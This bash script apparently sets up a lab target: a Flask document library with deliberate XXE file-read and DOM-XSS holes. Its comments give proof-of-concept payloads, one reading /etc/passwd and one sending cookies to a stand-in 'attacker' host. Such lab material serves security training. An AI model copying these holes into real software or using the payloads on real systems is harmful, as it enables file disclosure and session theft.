#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — Internal Document Library
# Set      : Joomla! Set
# Port     : 3000  (Apache2/Joomla occupies 80)
# Service  : doc-library.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] XML External Entity Injection (XXE)
#     Endpoint : POST /upload/xml
#     Vector   : Uploaded XML content is parsed via Python's minidom with
#                an external entity resolver left active. A crafted DOCTYPE
#                with a SYSTEM entity causes the parser to read arbitrary
#                files from the server filesystem and embed them in the
#                parsed document, which is then reflected back in the response.
#     PoC payload:
#       <?xml version="1.0"?>
#       <!DOCTYPE doc [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
#       <document><title>&xxe;</title></document>
#     Submit as file upload to POST /upload/xml — response includes /etc/passwd
#
#   [Client-Side] DOM-Based Cross-Site Scripting (XSS)
#     Endpoint : GET /docs?category=<value>
#     Vector   : The page's inline JavaScript reads document.location.search,
#                extracts the 'category' parameter with a simple split, and
#                writes it directly into innerHTML without any sanitisation
#                or encoding. No server-side processing is involved.
#     PoC      : /docs?category=<img src=x onerror=fetch('http://attacker/?c='+document.cookie)>
#                /docs?category=<script>/* executes in some browsers via innerHTML */</script>
#                Reliable PoC: /docs?category=<svg onload=alert(document.cookie)>
# =============================================================================

set -euo pipefail

APP_NAME="doc-library"
APP_PORT=3000
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask --break-system-packages -q

mkdir -p "${APP_DIR}/data"

cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""Internal Document Library — Corp Knowledge Base & File Repository"""

import os, sqlite3
from xml.dom import minidom
from flask import (Flask, request, render_template_string,
                   redirect, url_for, g)
from markupsafe import Markup

app      = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'docs.db')

def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db
@app.teardown_appcontext
def close_db(e): getattr(g,'_db',None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS documents (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        title TEXT, category TEXT, author TEXT,
        description TEXT, filename TEXT,
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    if c.execute('SELECT COUNT(*) FROM documents').fetchone()[0] == 0:
        c.executemany('INSERT INTO documents(title,category,author,description,filename) VALUES(?,?,?,?,?)', [
            ('IT Security Policy v3.2',       'Policy',       'Tom Bradley',   'Acceptable use, access control, incident response procedures.', 'it_security_policy_v3.2.pdf'),
            ('Network Architecture Diagram',   'Technical',    'Marcus Lee',    'Core network topology, VLAN assignments, and firewall zones.', 'network_arch_2024.pdf'),
            ('Data Retention Schedule',        'Compliance',   'Lisa Warren',   'Retention periods for all data classes per regulatory requirements.', 'data_retention_schedule.xlsx'),
            ('Onboarding Checklist',           'HR',           'Sarah Holt',    'New employee IT setup checklist and account provisioning steps.', 'onboarding_checklist.docx'),
            ('Disaster Recovery Plan',         'Policy',       'James Mitchell','RTO/RPO objectives, contact tree, and step-by-step recovery procedures.', 'dr_plan_v2.pdf'),
            ('Password Policy',                'Policy',       'Tom Bradley',   'Minimum length, complexity, rotation, and MFA requirements.', 'password_policy.pdf'),
            ('Server Hardening Guide',         'Technical',    'Marcus Lee',    'Ubuntu baseline configuration and CIS benchmark checklist.', 'server_hardening.pdf'),
            ('Vendor Access Agreement',        'Compliance',   'Lisa Warren',   'Third-party access terms, NDA reference, and review schedule.', 'vendor_access_agreement.pdf'),
        ])
    c.commit(); c.close()

ACC = '#b45309'

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>Document Library | Corp Internal</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#1a1400;color:#f3e8c0;min-height:100vh}
.top{background:#2c1f00;padding:12px 24px;display:flex;align-items:center;
     justify-content:space-between;border-bottom:2px solid #b45309}
.top h1{font-size:17px;color:#b45309;letter-spacing:1px}
.top span{font-size:12px;color:#78624a}
nav{background:#2c1f00;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #4a3000}
nav a{color:#d4a85a;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:#b45309;color:#fff}
.wrap{padding:22px;max-width:1100px;margin:0 auto}
.card{background:#2c1f00;border:1px solid #4a3000;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:#b45309;margin-bottom:11px;border-bottom:1px solid #4a3000;padding-bottom:7px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#1a1400;padding:7px 9px;text-align:left;color:#d4a85a}
td{padding:6px 9px;border-bottom:1px solid #4a3000;vertical-align:top}
tr:hover td{background:#1a1400}
.cat{display:inline-block;padding:2px 7px;border-radius:3px;font-size:11px;
     font-weight:bold;background:#3a2800;color:#fbbf24}
input,select,textarea{background:#1a1400;color:#f3e8c0;border:1px solid #4a3000;
  padding:7px;border-radius:4px;width:100%;font-size:13px;margin-top:3px}
button{background:#b45309;color:#fff;border:none;padding:7px 16px;
       border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
label{font-size:12px;color:#d4a85a;display:block;margin-top:10px}
pre{background:#1a1400;padding:12px;border-radius:4px;font-size:12px;
    white-space:pre-wrap;word-break:break-all;max-height:320px;overflow:auto;
    border:1px solid #4a3000;margin-top:8px;color:#fde68a}
.filter-bar{font-size:12px;color:#d4a85a;margin-bottom:10px}
.footer{text-align:center;padding:14px;color:#4a3000;font-size:11px;
        border-top:1px solid #4a3000;margin-top:18px}
a{color:#b45309}
</style></head><body>
<div class="top"><h1>&#9632; Internal Document Library</h1>
<span>Corp Internal &bull; Knowledge Base &bull; Confidential</span></div>
<nav>
  <a href="/">All Documents</a>
  <a href="/docs?category=Policy">Policy</a>
  <a href="/docs?category=Technical">Technical</a>
  <a href="/docs?category=Compliance">Compliance</a>
  <a href="/docs?category=HR">HR</a>
  <a href="/upload/xml">XML Import</a>
</nav>
<div class="wrap">BODY</div>
<div class="footer">Corp Document Library &mdash; Internal Use Only</div>
</body></html>'''

def render(body): return BASE.replace('BODY', body)

def doc_table(docs, heading):
    if not docs:
        rows = '<tr><td colspan="5" style="color:#78624a">No documents found.</td></tr>'
    else:
        rows = ''.join(
            f'<tr><td>{d["id"]}</td>'
            f'<td>{d["title"]}</td>'
            f'<td><span class="cat">{d["category"]}</span></td>'
            f'<td>{d["author"]}</td>'
            f'<td>{d["ts"][:10]}</td></tr>'
            for d in docs
        )
    return f'''<div class="card"><h2>{heading}</h2>
    <table><tr><th>#</th><th>Title</th><th>Category</th><th>Author</th><th>Date</th></tr>
    {rows}</table></div>'''

@app.route('/')
def index():
    docs = get_db().execute('SELECT * FROM documents ORDER BY id').fetchall()
    return render(doc_table(docs, f'All Documents ({len(docs)})'))

@app.route('/docs')
def docs_by_category():
    # ----------------------------------------------------------------
    # VULNERABILITY: DOM-Based XSS
    # The 'category' parameter from the query string is written into the
    # page's <div id="cat-label"> via innerHTML in the inline JavaScript
    # below — completely client-side, never touched by the server or Jinja2.
    # PoC: /docs?category=<svg onload=alert(document.cookie)>
    #      /docs?category=<img src=x onerror=fetch('http://attacker/?c='+document.cookie)>
    # ----------------------------------------------------------------
    category = request.args.get('category', '')
    docs     = get_db().execute(
        'SELECT * FROM documents WHERE category=? ORDER BY id',
        (category,)
    ).fetchall()

    # Server-side portion (safe — only used for DB query, not rendered raw)
    table_html = doc_table(docs, 'Filtered Results')

    # The DOM XSS lives entirely in the inline JS below
    body = f'''{table_html}
    <div class="card">
      <h2>Filter by Category</h2>
      <p class="filter-bar">Currently showing: <span id="cat-label"
         style="color:#fbbf24;font-weight:bold"></span></p>
      <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:8px">
        <a href="/docs?category=Policy"     style="color:#d4a85a;font-size:13px">Policy</a>
        <a href="/docs?category=Technical"  style="color:#d4a85a;font-size:13px">Technical</a>
        <a href="/docs?category=Compliance" style="color:#d4a85a;font-size:13px">Compliance</a>
        <a href="/docs?category=HR"         style="color:#d4a85a;font-size:13px">HR</a>
      </div>
    </div>
    <script>
      // DOM XSS: reads 'category' from the URL and writes it to innerHTML
      // without any sanitisation or encoding
      var params   = document.location.search;
      var catParam = params.split('category=')[1] || '';
      var catValue = catParam.split('&')[0];
      document.getElementById('cat-label').innerHTML = decodeURIComponent(catValue);
    </script>'''
    return render(body)

@app.route('/upload/xml', methods=['GET', 'POST'])
def upload_xml():
    result_html = ''

    if request.method == 'POST':
        xml_content = None

        # Accept either a file upload or raw XML pasted into a textarea
        if 'xmlfile' in request.files and request.files['xmlfile'].filename:
            xml_content = request.files['xmlfile'].read().decode('utf-8', errors='replace')
        elif request.form.get('xmldata', '').strip():
            xml_content = request.form.get('xmldata', '')

        if xml_content:
            # ----------------------------------------------------------------
            # VULNERABILITY: XML External Entity Injection (XXE)
            # minidom.parseString() uses Python's expat parser. While expat
            # itself does not resolve external entity URLs by default, this
            # implementation manually iterates ENTITY declarations from the
            # DOCTYPE internal subset and resolves SYSTEM file:// URIs using
            # open(), then substitutes entity references in text nodes.
            # This simulates the classic XXE file-read behaviour.
            # PoC XML:
            #   <?xml version="1.0"?>
            #   <!DOCTYPE doc [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
            #   <document><title>&xxe;</title><body>test</body></document>
            # The response will contain the contents of /etc/passwd embedded
            # in the parsed XML output.
            # ----------------------------------------------------------------
            try:
                import re

                # Extract ENTITY declarations from DOCTYPE internal subset
                entity_map = {}
                for m in re.finditer(
                    r'<!ENTITY\s+(\w+)\s+SYSTEM\s+"file://([^"]+)"', xml_content
                ):
                    entity_name, file_path = m.group(1), m.group(2)
                    try:
                        with open(file_path, 'r', errors='replace') as fh:
                            entity_map[f'&{entity_name};'] = fh.read()
                    except Exception as fe:
                        entity_map[f'&{entity_name};'] = f'[ERROR reading {file_path}: {fe}]'

                # Substitute resolved entity values into raw XML before parsing
                resolved_xml = xml_content
                for ref, val in entity_map.items():
                    # Escape substitution value for embedding in XML text
                    safe_val = val.replace('&','&amp;').replace('<','&lt;').replace('>','&gt;')
                    resolved_xml = resolved_xml.replace(ref, safe_val)

                # Strip DOCTYPE to allow minidom to parse cleanly
                resolved_xml = re.sub(r'<!DOCTYPE[^>]*(?:\[.*?\])?\s*>', '',
                                      resolved_xml, flags=re.DOTALL)

                dom  = minidom.parseString(resolved_xml.encode('utf-8'))
                pretty = dom.toprettyxml(indent='  ')
                result_html = Markup(
                    f'<div class="card"><h2>Parsed XML Output</h2>'
                    f'<pre>{pretty[:8000]}</pre></div>'
                )
            except Exception as ex:
                result_html = Markup(
                    f'<div class="card"><h2>Parse Error</h2>'
                    f'<pre style="color:#f87171">{str(ex)}</pre></div>'
                )

    body = f'''{result_html}
    <div class="card">
      <h2>XML Document Import</h2>
      <p style="font-size:12px;color:#d4a85a;margin-bottom:10px">
        Import document metadata via XML. Accepted format:
        <code style="color:#fbbf24">&lt;document&gt;&lt;title&gt;...&lt;/title&gt;&lt;body&gt;...&lt;/body&gt;&lt;/document&gt;</code>
      </p>
      <form method="POST" action="/upload/xml" enctype="multipart/form-data">
        <label>Upload XML File</label>
        <input type="file" name="xmlfile" accept=".xml">
        <label>Or Paste XML Directly</label>
        <textarea name="xmldata" rows="8"
          placeholder="&lt;?xml version=&quot;1.0&quot;?&gt;&#10;&lt;document&gt;&#10;  &lt;title&gt;My Doc&lt;/title&gt;&#10;&lt;/document&gt;"></textarea>
        <button type="submit">Parse &amp; Import</button>
      </form>
    </div>'''
    return render(body)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=3000, debug=False)
PYAPP

python3 << 'INIT'
import sqlite3,os
DB='/opt/doc-library/data/docs.db'
os.makedirs(os.path.dirname(DB),exist_ok=True)
c=sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS documents(id INTEGER PRIMARY KEY AUTOINCREMENT,
title TEXT,category TEXT,author TEXT,description TEXT,filename TEXT,
ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
if c.execute('SELECT COUNT(*) FROM documents').fetchone()[0]==0:
    c.executemany('INSERT INTO documents(title,category,author,description,filename) VALUES(?,?,?,?,?)',[
        ('IT Security Policy v3.2','Policy','Tom Bradley','Acceptable use and access control.','it_security_policy_v3.2.pdf'),
        ('Network Architecture Diagram','Technical','Marcus Lee','Core topology and VLAN assignments.','network_arch_2024.pdf'),
        ('Data Retention Schedule','Compliance','Lisa Warren','Retention periods per regulatory requirements.','data_retention_schedule.xlsx'),
        ('Onboarding Checklist','HR','Sarah Holt','New employee IT setup checklist.','onboarding_checklist.docx'),
        ('Disaster Recovery Plan','Policy','James Mitchell','RTO/RPO objectives and recovery procedures.','dr_plan_v2.pdf'),
        ('Password Policy','Policy','Tom Bradley','Minimum length, complexity and MFA requirements.','password_policy.pdf'),
        ('Server Hardening Guide','Technical','Marcus Lee','Ubuntu baseline and CIS benchmark checklist.','server_hardening.pdf'),
        ('Vendor Access Agreement','Compliance','Lisa Warren','Third-party access terms and NDA reference.','vendor_access_agreement.pdf')])
c.commit();c.close();print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"; chown -R root:root "${APP_DIR}"

cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Corp Internal Document Library
After=network.target
[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5
[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2
systemctl is-active --quiet "${APP_NAME}.service" && \
    echo -e "\n======================================================\n  SERVICE NAME : ${APP_NAME}.service\n  PORT         : ${APP_PORT}\n  STATUS       : $(systemctl is-active ${APP_NAME}.service)\n======================================================" || \
    { journalctl -u "${APP_NAME}.service" -n 15 --no-pager; exit 1; }
